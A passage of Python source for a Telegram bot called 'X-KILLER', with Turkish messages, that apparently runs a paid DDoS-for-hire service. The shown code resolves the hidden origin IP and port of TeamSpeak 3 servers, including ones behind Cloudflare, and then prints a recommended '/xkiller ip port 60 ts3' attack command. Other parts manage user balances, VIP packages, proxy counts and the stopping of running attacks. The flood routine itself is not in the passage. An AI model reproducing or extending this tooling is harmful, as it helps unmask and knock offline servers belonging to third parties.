            "🎙 *TS3 Static IP Resolver*\n"
            "──────────────────────────\n"
            "Kullanım: `/ts3resolver <ts3.domain.com>`\n\n"
            "ℹ️ TSDNS, DNS SRV ve Subdomain taraması yaparak \n"
            "TS3 sunucusunun gizli IP ve Port'unu tespit eder.",
            parse_mode="Markdown"
        )
        return

    domain = resolver.clean_domain(args[1])
    if not domain:
        bot.reply_to(message, "❌ Geçersiz adres.")
        return

    scanning_msg = bot.reply_to(
        message,
        f"⏳ *TS3 IP Taraması başlıyor...*\n"
        f"🎯 Hedef: `{domain}`\n"
        f"🔎 Yöntemler: DNS SRV • TSDNS • IPv6 • Subdomain\n",
        parse_mode="Markdown"
    )

    def do_ts3_resolve():
        try:
            res = resolver.ts3_resolve(domain)
            results = res['results']
            best = res['best']

            lines = [
                f"🎙 *TS3 RESOLVER SONUCU*",
                f"━━━━━━━━━━━━━━━━━━━━━━━━━━",
                f"🎯 *Hedef:* `{domain}`",
                ""
            ]

            if not results:
                lines.append("❌ *TS3 IP/Port bulunamadı.*")
            else:
                lines.append(f"✅ *Bulunan IP Adayları ({len(results)}):*")
                for r in results:
                    cf_flag = "☁️ (CF)" if r['is_cf'] else "✅"
                    lines.append(
                        f"├─ `{r['ip']}:{r['port']}` {cf_flag}\n"
                        f"│   └─ Yöntem: {r['method']}"
                    )

                if best:
                    lines.append("")
                    lines.append("💡 *Önerilen Saldırı Komutu:*")
                    lines.append(f"`/xkiller {best['ip']} {best['port']} 60 ts3`")

            lines.append("━━━━━━━━━━━━━━━━━━━━━━━━━━")
            final_text = "\n".join(lines)

            try:
                bot.edit_message_text(
                    final_text,
                    chat_id=scanning_msg.chat.id,
                    message_id=scanning_msg.message_id,
                    parse_mode="Markdown"
                )
            except Exception:
                bot.send_message(message.chat.id, final_text, parse_mode="Markdown")

        except Exception as e:
            try:
                bot.edit_message_text(
                    f"❌ Tarama sırasında hata: `{str(e)}`",
                    chat_id=scanning_msg.chat.id,
                    message_id=scanning_msg.message_id,
                    parse_mode="Markdown"
                )
            except Exception:
                pass

    t = threading.Thread(target=do_ts3_resolve, daemon=True)
    t.start()


# ══════════════════════════════════════════════════════════════
# CALLBACK HANDLER
# ══════════════════════════════════════════════════════════════

@bot.callback_query_handler(func=lambda call: True)
def handle_all_callbacks(call):
    user_id = call.from_user.id

    if call.data.startswith("lang_"):
        lang = call.data.split("_")[1]
        db.set_user_language(user_id, lang)
        bot.answer_callback_query(call.id)

        balance, spent_xc, total_tests, reg_time, is_admin, pkg_key, _ = db.get_balance_info(user_id)
        role = get_text(user_id, 'admin_role' if is_admin else 'user_role')
        pkg_display = get_package_display(user_id, pkg_key, lang)
        welcome_text = get_text(
            user_id, 'welcome',
            balance=balance, role=role,
            proxy_count=proxies.get_proxy_count_str(),
            package_name=pkg_display
        )
        bot.send_message(call.message.chat.id, welcome_text, parse_mode="Markdown")

    elif call.data.startswith("stop_"):
        target_owner_id = int(call.data.split("_")[1])

        if user_id != target_owner_id:
            balance, spent_xc, total_tests, reg_time, is_admin, pkg_key, _ = db.get_balance_info(user_id)
            if not is_admin:
                alert_text = "Bu saldırıyı sadece başlatan kişi veya yöneticiler durdurabilir. / Only the initiator or admins can stop this."
                bot.answer_callback_query(call.id, alert_text, show_alert=True)
                return

        with active_tests_lock:
            attack_info = running_attacks.get(target_owner_id)

        if attack_info:
            attack_info['event'].set()
            bot.answer_callback_query(call.id, get_text(user_id, 'test_stopping'))
        else:
            bot.answer_callback_query(call.id, get_text(user_id, 'no_running_test'))


if __name__ == "__main__":
    print("[!] X-KILLER Bot starting... (VIP system, L7 enhanced, per-user single test)")
    bot.infinity_polling()
